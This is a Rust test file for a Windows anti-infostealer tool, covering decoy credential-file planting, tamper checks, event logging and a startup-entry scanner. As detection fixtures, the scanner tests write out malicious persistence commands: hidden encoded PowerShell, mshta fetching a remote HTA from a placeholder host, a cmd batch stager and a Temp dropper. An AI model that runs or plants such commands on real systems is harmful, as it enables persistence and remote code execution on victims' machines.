use fypos_core::{
    assess_suspicious_entry, classify_protection_state, diff_baselines, extract_executable_path,
    format_unix_local, list_startup_backups, now_utc_iso8601, parse_utc_iso8601,
    restore_startup_backup, save_startup_backup, sha256_hex, unresolved_frozen_incidents,
    verify_authenticode, Config, DaemonStatus, DecoyManager, DecoyManifest, DecoySpec, EventAction,
    EventRecord, LogStore, PathContext, PlantFileOutcome, ProtectionState, RemoveOutcome,
    StartupBaseline, StartupDiff, StartupEntry, StartupSource, VerifyOutcome, WhitelistSpec,
};
use std::fs;
use std::path::PathBuf;
use tempfile::TempDir;

fn repo_spec_path(name: &str) -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("..")
        .join("..")
        .join("specs")
        .join(name)
}

fn test_path_context(root: &TempDir) -> PathContext {
    let base = root.path();
    let mut ctx = PathContext::with_env([
        (
            "USERPROFILE",
            base.join("User").to_string_lossy().to_string(),
        ),
        (
            "APPDATA",
            base.join("User\\AppData\\Roaming")
                .to_string_lossy()
                .to_string(),
        ),
        (
            "LOCALAPPDATA",
            base.join("User\\AppData\\Local")
                .to_string_lossy()
                .to_string(),
        ),
        (
            "ProgramFiles",
            base.join("Program Files").to_string_lossy().to_string(),
        ),
        (
            "ProgramFiles(x86)",
            base.join("Program Files (x86)")
                .to_string_lossy()
                .to_string(),
        ),
        (
            "ProgramData",
            base.join("ProgramData").to_string_lossy().to_string(),
        ),
        (
            "SystemRoot",
            base.join("Windows").to_string_lossy().to_string(),
        ),
    ]);
    ctx.steam_path = Some(
        base.join("User\\AppData\\Local\\Programs\\Steam")
            .to_string_lossy()
            .to_string(),
    );
    ctx
}

#[test]
fn parses_real_decoys_and_whitelist_specs() {
    let decoys = DecoySpec::load(repo_spec_path("decoys.toml")).expect("parse decoys.toml");
    assert!(!decoys.variables.is_empty());
    assert!(!decoys.pools.is_empty());
    assert!(!decoys.browser_secrets.chromium.is_empty());
    assert!(!decoys.chromium_wallet_addons.is_empty());
    assert!(!decoys.firefox_wallet_addons.is_empty());
    assert!(decoys.get("brave").is_some());
    assert!(decoys.get("steam").is_some());
    assert!(decoys.get("metamask").is_some());
    assert!(!decoys.wallet_apps.is_empty());

    let steam = decoys.get("steam").unwrap();
    assert_eq!(steam.registry.len(), 1);
    assert_eq!(steam.registry[0].value, "SteamPath");

    let whitelist =
        WhitelistSpec::load(repo_spec_path("whitelist.toml")).expect("parse whitelist.toml");
    assert!(whitelist.is_protected_name("System"));
    assert!(whitelist.is_protected_name("LSASS.EXE"));
    assert!(whitelist.is_protected_name("explorer.exe"));
    assert!(whitelist.is_protected_name("MsMpEng.exe"));
    assert!(!whitelist.is_protected_name("totally_not_whitelisted.exe"));
    assert!(!whitelist.known_readers.is_empty());
    assert!(whitelist.is_trusted_vendor_signer("ESET, spol. s r.o."));
    assert!(whitelist.is_trusted_vendor_signer("Veeam Software Group GmbH"));
    assert!(!whitelist.is_trusted_vendor_signer("Unknown Publisher"));
}

#[test]
fn expands_windows_env_vars_and_spec_placeholders() {
    let decoys = DecoySpec::load(repo_spec_path("decoys.toml")).expect("parse decoys.toml");
    let ctx = PathContext::with_env([
        ("USERPROFILE", r"C:\Users\Alice"),
        ("APPDATA", r"C:\Users\Alice\AppData\Roaming"),
        ("LOCALAPPDATA", r"C:\Users\Alice\AppData\Local"),
        ("ProgramFiles", r"C:\Program Files"),
        ("ProgramFiles(x86)", r"C:\Program Files (x86)"),
    ]);

    // Case-insensitive env expansion, preserving unknown vars.
    assert_eq!(
        ctx.expand_env(r"%localappdata%\Test\%unknown%\data"),
        r"C:\Users\Alice\AppData\Local\Test\%unknown%\data"
    );

    // Entry-scoped {user-data} + {leveldb:...} expansion.
    let brave = decoys.get("brave").unwrap();
    let login_data = ctx.expand_spec_path(&brave.files[1].path, &decoys, Some(brave));
    assert_eq!(
        login_data,
        r"C:\Users\Alice\AppData\Local\BraveSoftware\Brave-Browser\User Data\Default\Login Data"
    );
    let leveldb = ctx.expand_spec_path(&brave.files[5].path, &decoys, Some(brave));
    assert!(leveldb.ends_with(r"Local Storage\leveldb\000003.log"));

    // `{pick:key:pool}` expansion is deterministic and draws from the spec pool.
    let home_pw = decoys.get("home-passwords").unwrap();
    let pw1 = ctx.expand_spec_path(&home_pw.files[0].path, &decoys, Some(home_pw));
    let pw2 = ctx.expand_spec_path(&home_pw.files[0].path, &decoys, Some(home_pw));
    assert_eq!(pw1, pw2);
    assert!(pw1.starts_with(r"C:\Users\Alice\"));
    let filename = pw1.rsplit('\\').next().unwrap();
    assert!(decoys.pools["passwords"].iter().any(|p| p == filename));

    // `{decoy-browser}` and `{firefox-default}` and `{inner-first:...}` expansions.
    let metamask = decoys.get("metamask").unwrap();
    let mm_path = ctx.expand_spec_path(&metamask.files[0].path, &decoys, Some(metamask));
    assert!(mm_path.starts_with(r"C:\Users\Alice\AppData\Local\Vivaldi\User Data\Default\"));

    let firefox = decoys.get("firefox").unwrap();
    let ff_logins = ctx.expand_spec_path(&firefox.files[1].path, &decoys, Some(firefox));
    assert!(ff_logins.contains("w7d2kq9p.default-release-1"));

    let inner = decoys.get("inner-discord").unwrap();
    let inner_path = ctx.expand_spec_path(&inner.files[0].path, &decoys, Some(inner));
    assert!(inner_path.ends_with(r"Local Storage\leveldb\000000-1.ldb"));

    // Registry `slash-lower` formatting for Steam.
    let steam = decoys.get("steam").unwrap();
    let steam_val = ctx.format_registry_value(&steam.registry[0], &decoys, steam);
    assert_eq!(steam_val, "c:/users/alice/appdata/local/programs/steam");
}

#[test]
fn decoy_manager_detects_plants_verifies_and_safely_removes() {
    let temp = TempDir::new().unwrap();
    let ctx = test_path_context(&temp);
    let decoys = DecoySpec::load(repo_spec_path("decoys.toml")).unwrap();
    let manager = DecoyManager::new(decoys);
    let mut manifest = DecoyManifest::default();

    // Auto-detect wildcard marker (Roblox).
    let fake_roblox_exe = temp
        .path()
        .join(r"User\AppData\Local\Roblox\Versions\version-abc123\RobloxPlayerBeta.exe");
    fs::create_dir_all(fake_roblox_exe.parent().unwrap()).unwrap();
    fs::write(&fake_roblox_exe, b"stub").unwrap();
    let roblox = manager.detect_entry(manager.spec().get("roblox").unwrap(), &ctx);
    assert!(roblox.is_app_installed);
    assert_eq!(roblox.installed_markers.len(), 1);

    // Pre-create a real user file where `brave` Local State would go; plant must NOT overwrite it.
    let brave_local_state = temp
        .path()
        .join(r"User\AppData\Local\BraveSoftware\Brave-Browser\User Data\Local State");
    fs::create_dir_all(brave_local_state.parent().unwrap()).unwrap();
    fs::write(&brave_local_state, b"REAL_USER_DATA").unwrap();

    // Plant Brave decoys.
    let report = manager.plant_decoy("brave", &ctx, &mut manifest).unwrap();
    assert!(matches!(
        &report.outcomes[0],
        PlantFileOutcome::SkippedExisting { path } if path == &brave_local_state
    ));
    assert_eq!(fs::read(&brave_local_state).unwrap(), b"REAL_USER_DATA");

    // Verify planted Login Data has a genuine SQLite 3 header & schema.
    let login_data = temp
        .path()
        .join(r"User\AppData\Local\BraveSoftware\Brave-Browser\User Data\Default\Login Data");
    let db_bytes = fs::read(&login_data).unwrap();
    assert!(db_bytes.starts_with(b"SQLite format 3\0"));
    assert!(db_bytes.windows(6).any(|w| w == b"logins"));
    assert!(db_bytes.len() >= 4096 * 3);

    // Re-planting is idempotent.
    let report2 = manager.plant_decoy("brave", &ctx, &mut manifest).unwrap();
    assert!(report2.outcomes.iter().any(|o| matches!(
        o,
        PlantFileOutcome::AlreadyPlanted { path } if path == &login_data
    )));

    // Verify passes initially.
    let verified = manager.verify_decoy("brave", &manifest);
    assert!(verified.all_verified());

    // Tamper with Login Data -> verify detects Modified, non-force remove skips it.
    fs::write(&login_data, b"TAMPERED").unwrap();
    let after_tamper = manager.verify_decoy("brave", &manifest);
    assert!(after_tamper.outcomes.iter().any(|o| matches!(
        o,
        VerifyOutcome::Modified { path, .. } if path == &login_data
    )));

    let rm_safe = manager.remove_decoy("brave", &mut manifest, false).unwrap();
    assert!(rm_safe.outcomes.iter().any(|o| matches!(
        o,
        RemoveOutcome::SkippedModified { path } if path == &login_data
    )));
    assert!(login_data.exists());
    // Untracked real user file must still exist untouched.
    assert!(brave_local_state.exists());
    assert_eq!(fs::read(&brave_local_state).unwrap(), b"REAL_USER_DATA");

    // Force remove cleans up the tampered tracked file, still never touching real user data.
    let rm_force = manager.remove_decoy("brave", &mut manifest, true).unwrap();
    assert!(rm_force.outcomes.iter().any(|o| matches!(
        o,
        RemoveOutcome::Removed { path } if path == &login_data
    )));
    assert!(!login_data.exists());
    assert!(brave_local_state.exists());

    // Manifest save/load round-trip.
    let manifest_path = temp.path().join("decoys_manifest.json");
    manifest.save(&manifest_path).unwrap();
    let reloaded = DecoyManifest::load(&manifest_path).unwrap();
    assert!(reloaded.files_for_decoy("brave").is_empty());
}

#[test]
fn config_and_events_jsonl_round_trip() {
    let temp = TempDir::new().unwrap();

    // Config save/load round-trip (empty and populated allowed_programs + custom_decoy_paths).
    let cfg_path = temp.path().join("config.toml");
    let cfg = Config {
        monitoring_enabled: false,
        freeze_on_hit: true,
        notifications_enabled: false,
        auto_update_enabled: true,
        enabled_decoys: vec!["brave".to_string(), "steam".to_string()],
        custom_decoy_paths: Default::default(),
        trusted_paths: Default::default(),
        allowed_programs: Default::default(),
    };
    cfg.save(&cfg_path).unwrap();
    let loaded_cfg = Config::load(&cfg_path).unwrap();
    assert_eq!(loaded_cfg, cfg);

    let mut populated_cfg = cfg.clone();
    populated_cfg
        .custom_decoy_paths
        .insert("brave".to_string(), r"D:\Custom\Brave".to_string());
    populated_cfg.allow_program(r"C:\Tools\reader.exe", "ab".repeat(32));
    populated_cfg.save(&cfg_path).unwrap();
    let loaded_populated = Config::load(&cfg_path).unwrap();
    assert_eq!(loaded_populated, populated_cfg);

    // Events JSONL append-only round-trip.
    let log_path = temp.path().join("events.jsonl");
    let store = LogStore::new(&log_path);
    let ts = now_utc_iso8601();
    assert!(ts.ends_with('Z') && ts.len() == 20);

    let e1 = EventRecord {
        timestamp: ts.clone(),
        file_path: r"C:\Temp\stealer.exe".to_string(),
        sha256: Some(sha256_hex(b"sample-binary")),
        parent_process: Some(r"C:\Windows\explorer.exe".to_string()),
        command_line: Some(r#""C:\Temp\stealer.exe" --dump"#.to_string()),
        decoy_touched: "brave".to_string(),
        action: EventAction::Frozen,
        pid: 4242,
        process_start_time: Some(133_800_000_000_000_000),
        process_name: "stealer.exe".to_string(),
    };
    let e2 = EventRecord {
        timestamp: ts,
        file_path: r"C:\Windows\System32\SearchProtocolHost.exe".to_string(),
        sha256: None,
        parent_process: Some("SearchIndexer.exe".to_string()),
        command_line: None,
        decoy_touched: "home-passwords".to_string(),
        action: EventAction::AllowedWhitelisted,
        pid: 1337,
        process_start_time: None,
        process_name: "SearchProtocolHost.exe".to_string(),
    };

    store.append(&e1).unwrap();
    store.append(&e2).unwrap();

    let raw = fs::read_to_string(&log_path).unwrap();
    assert_eq!(raw.lines().count(), 2);

    let read_back = store.read_all().unwrap();
    assert_eq!(read_back, vec![e1, e2]);
}

#[test]
fn startup_scanner_diff_and_suspicious_heuristics() {
    let ctx = PathContext::with_env([
        ("TEMP", r"C:\Users\Alice\AppData\Local\Temp"),
        ("TMP", r"C:\Users\Alice\AppData\Local\Temp"),
        ("APPDATA", r"C:\Users\Alice\AppData\Roaming"),
        ("LOCALAPPDATA", r"C:\Users\Alice\AppData\Local"),
        ("ProgramFiles", r"C:\Program Files"),
        ("SystemRoot", r"C:\Windows"),
    ]);

    assert_eq!(
        extract_executable_path(r#""C:\Program Files\App\app.exe" --silent"#).as_deref(),
        Some(r"C:\Program Files\App\app.exe")
    );
    assert_eq!(
        extract_executable_path(r"powershell.exe -enc SQBFAFgA").as_deref(),
        Some("powershell.exe")
    );

    let legit_signed = StartupEntry {
        source: StartupSource::RegistryHklmRun,
        name: "SecurityHealth".to_string(),
        command: r"C:\Windows\System32\SecurityHealthSystray.exe".to_string(),
        executable_path: Some(r"C:\Windows\System32\SecurityHealthSystray.exe".to_string()),
        sha256: Some("aaaa".to_string()),
        signature_valid: Some(true),
        signer: Some("Microsoft Windows".to_string()),
    };

    let unchanged = StartupEntry {
        source: StartupSource::RegistryHkcuRun,
        name: "OneDrive".to_string(),
        command: r#""C:\Program Files\OneDrive\OneDrive.exe" /background"#.to_string(),
        executable_path: Some(r"C:\Program Files\OneDrive\OneDrive.exe".to_string()),
        sha256: Some("bbbb".to_string()),
        signature_valid: Some(true),
        signer: Some("Microsoft Corporation".to_string()),
    };

    let removed_entry = StartupEntry {
        source: StartupSource::StartupFolderUser,
        name: "OldApp.lnk".to_string(),
        command: r"C:\Users\Alice\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\OldApp.lnk".to_string(),
        executable_path: None,
        sha256: None,
        signature_valid: None,
        signer: None,
    };

    let suspicious_temp = StartupEntry {
        source: StartupSource::RegistryHkcuRun,
        name: "Updater".to_string(),
        command: r"%LOCALAPPDATA%\Temp\dropper.exe --persist".to_string(),
        executable_path: Some(r"C:\Users\Alice\AppData\Local\Temp\dropper.exe".to_string()),
        sha256: Some("cccc".to_string()),
        signature_valid: Some(false),
        signer: None,
    };

    let suspicious_ps = StartupEntry {
        source: StartupSource::ScheduledTask,
        name: "SyncTask".to_string(),
        command: r"powershell.exe -NoP -W Hidden -enc ZQBjAGgAbwA=".to_string(),
        executable_path: Some("powershell.exe".to_string()),
        sha256: None,
        signature_valid: Some(true),
        signer: Some("Microsoft Windows".to_string()),
    };

    let suspicious_wscript = StartupEntry {
        source: StartupSource::RegistryHkcuRunOnce,
        name: "Helper".to_string(),
        command: r"wscript.exe C:\Users\Alice\Downloads\run.vbs".to_string(),
        executable_path: Some(r"C:\Windows\System32\wscript.exe".to_string()),
        sha256: None,
        signature_valid: Some(true),
        signer: Some("Microsoft Windows".to_string()),
    };

    let suspicious_cmd = StartupEntry {
        source: StartupSource::RegistryHkcuRun,
        name: "CmdRun".to_string(),
        command: r"cmd.exe /c %APPDATA%\stage.bat".to_string(),
        executable_path: Some(r"C:\Windows\System32\cmd.exe".to_string()),
        sha256: None,
        signature_valid: Some(true),
        signer: Some("Microsoft Windows".to_string()),
    };

    let suspicious_mshta = StartupEntry {
        source: StartupSource::ScheduledTask,
        name: "HtaTask".to_string(),
        command: r"mshta.exe https://example.invalid/p.hta".to_string(),
        executable_path: Some("mshta.exe".to_string()),
        sha256: None,
        signature_valid: Some(true),
        signer: Some("Microsoft Windows".to_string()),
    };

    let baseline = StartupBaseline {
        captured_at: "2026-12-24T10:00:00Z".to_string(),
        entries: vec![
            legit_signed.clone(),
            unchanged.clone(),
            removed_entry.clone(),
        ],
    };
    let current = StartupBaseline {
        captured_at: "2026-12-24T12:00:00Z".to_string(),
        entries: vec![
            legit_signed,
            unchanged,
            suspicious_temp.clone(),
            suspicious_ps.clone(),
            suspicious_wscript.clone(),
            suspicious_cmd.clone(),
            suspicious_mshta.clone(),
        ],
    };

    assert!(assess_suspicious_entry(&current.entries[0], &ctx).is_empty());

    let diff = diff_baselines(&baseline, &current, &ctx);
    assert_eq!(diff.added.len(), 5);
    assert_eq!(diff.removed.len(), 1);
    assert_eq!(diff.suspicious.len(), 5);

    let temp_reasons = assess_suspicious_entry(&suspicious_temp, &ctx);
    assert!(temp_reasons
        .iter()
        .any(|r| r.contains("Temp") || r.contains("TEMP")));
    assert!(temp_reasons.iter().any(|r| r.contains("Authenticode")));

    let ps_reasons = assess_suspicious_entry(&suspicious_ps, &ctx);
    assert!(ps_reasons.iter().any(|r| r.contains("PowerShell")));

    let ws_reasons = assess_suspicious_entry(&suspicious_wscript, &ctx);
    assert!(ws_reasons.iter().any(|r| r.contains("wscript.exe")));
    assert!(ws_reasons.iter().any(|r| r.contains("Downloads")));

    let cmd_reasons = assess_suspicious_entry(&suspicious_cmd, &ctx);
    assert!(cmd_reasons.iter().any(|r| r.contains("cmd.exe /c")));

    let mshta_reasons = assess_suspicious_entry(&suspicious_mshta, &ctx);
    assert!(mshta_reasons.iter().any(|r| r.contains("mshta.exe")));

    // Persistence round-trip for baseline and diff JSON files.
    let temp = TempDir::new().unwrap();
    let base_path = temp.path().join("startup_baseline.json");
    let diff_path = temp.path().join("startup_diff.json");
    baseline.save(&base_path).unwrap();
    diff.save(&diff_path).unwrap();
    assert_eq!(StartupBaseline::load(&base_path).unwrap().entries.len(), 3);
    assert_eq!(StartupDiff::load(&diff_path).unwrap().suspicious.len(), 5);
}

#[cfg(windows)]
#[test]
fn authenticode_handles_unsigned_temp_file() {
    let temp = TempDir::new().unwrap();
    let dummy = temp.path().join("unsigned.exe");
    fs::write(&dummy, b"not a signed pe").unwrap();
    let sig = verify_authenticode(&dummy);
    assert!(!sig.is_valid);
    assert!(sig.signer.is_none());
}

#[test]
fn classifies_all_protection_states() {
    let now = 1_700_000_100;
    let healthy = DaemonStatus {
        pid: 1234,
        updated_at_unix: now - 2,
        updated_at: "2026-12-24T12:00:00Z".to_string(),
        monitoring_enabled: true,
        etw_running: true,
        armed_decoys: 5,
        error: None,
    };

    assert_eq!(
        classify_protection_state(false, Some(&healthy), now, 5),
        ProtectionState::Off
    );
    assert_eq!(
        classify_protection_state(true, None, now, 5),
        ProtectionState::NotRunning
    );

    let stale = DaemonStatus {
        updated_at_unix: now - 60,
        ..healthy.clone()
    };
    assert_eq!(
        classify_protection_state(true, Some(&stale), now, 5),
        ProtectionState::NotRunning
    );

    let err_status = DaemonStatus {
        error: Some("whitelist missing".to_string()),
        ..healthy.clone()
    };
    assert_eq!(
        classify_protection_state(true, Some(&err_status), now, 5),
        ProtectionState::Error("whitelist missing".to_string())
    );

    let etw_stopped = DaemonStatus {
        etw_running: false,
        ..healthy.clone()
    };
    assert!(matches!(
        classify_protection_state(true, Some(&etw_stopped), now, 5),
        ProtectionState::Error(_)
    ));

    let no_decoys = DaemonStatus {
        armed_decoys: 0,
        ..healthy.clone()
    };
    assert_eq!(
        classify_protection_state(true, Some(&no_decoys), now, 0),
        ProtectionState::NoDecoysArmed
    );

    assert_eq!(
        classify_protection_state(true, Some(&healthy), now, 5),
        ProtectionState::Protected
    );

    // DaemonStatus atomic save/load round-trip.
    let temp = TempDir::new().unwrap();
    let status_path = temp.path().join("daemon_status.json");
    healthy.save(&status_path).unwrap();
    assert_eq!(DaemonStatus::load(&status_path).unwrap(), healthy);
}

#[test]
fn startup_backup_save_list_and_restore_folder_file() {
    let temp = TempDir::new().unwrap();
    let backup_dir = temp.path().join("startup_backups");
    let startup_file = temp.path().join("MyApp.lnk");
    fs::write(&startup_file, b"SHORTCUT_BYTES").unwrap();

    let entry = StartupEntry {
        source: StartupSource::StartupFolderUser,
        name: "MyApp.lnk".to_string(),
        command: startup_file.to_string_lossy().to_string(),
        executable_path: Some(startup_file.to_string_lossy().to_string()),
        sha256: None,
        signature_valid: Some(false),
        signer: None,
    };

    let backup = save_startup_backup(&entry, &backup_dir).unwrap();
    assert!(backup.backup_file.is_some());
    assert_eq!(list_startup_backups(&backup_dir).len(), 1);

    // Simulate removal, verify restore brings back the exact file and clears metadata.
    fs::remove_file(&startup_file).unwrap();
    assert!(!startup_file.exists());

    // Refuse to overwrite if destination already exists.
    fs::write(&startup_file, b"EXISTING").unwrap();
    assert!(restore_startup_backup(&backup, &backup_dir).is_err());
    assert_eq!(fs::read(&startup_file).unwrap(), b"EXISTING");

    fs::remove_file(&startup_file).unwrap();
    restore_startup_backup(&backup, &backup_dir).unwrap();
    assert_eq!(fs::read(&startup_file).unwrap(), b"SHORTCUT_BYTES");
    assert!(list_startup_backups(&backup_dir).is_empty());
}

#[test]
fn unresolved_incidents_and_local_time_formatting() {
    let make = |pid: u32, start: Option<u64>, path: &str, action: EventAction| EventRecord {
        timestamp: "2026-12-25T11:58:00Z".to_string(),
        file_path: path.to_string(),
        sha256: None,
        parent_process: None,
        command_line: None,
        decoy_touched: "home-passwords".to_string(),
        action,
        pid,
        process_start_time: start,
        process_name: "reader.exe".to_string(),
    };

    let events = vec![
        make(100, Some(1000), r"C:\Temp\reader.exe", EventAction::Frozen),
        make(100, Some(1000), r"C:\Temp\reader.exe", EventAction::Resumed),
        make(200, Some(2000), r"C:\Temp\reader.exe", EventAction::Frozen),
        make(
            200,
            Some(2000),
            r"C:\Temp\reader.exe",
            EventAction::Quarantined,
        ),
        // Reused PID 100 with a different start time stays unresolved!
        make(100, Some(9999), r"C:\Temp\reader.exe", EventAction::Frozen),
    ];

    let held = unresolved_frozen_incidents(&events);
    assert_eq!(held.len(), 1);
    assert_eq!(held[0].process_start_time, Some(9999));

    // UTC -> IST (+05:30) and negative offset (-08:00).
    let secs = parse_utc_iso8601("2026-12-25T11:58:00Z").unwrap();
    assert_eq!(
        format_unix_local(secs, 5 * 3600 + 30 * 60),
        "2026-12-25 17:28:00"
    );
    assert_eq!(format_unix_local(secs, -8 * 3600), "2026-12-25 03:58:00");
}
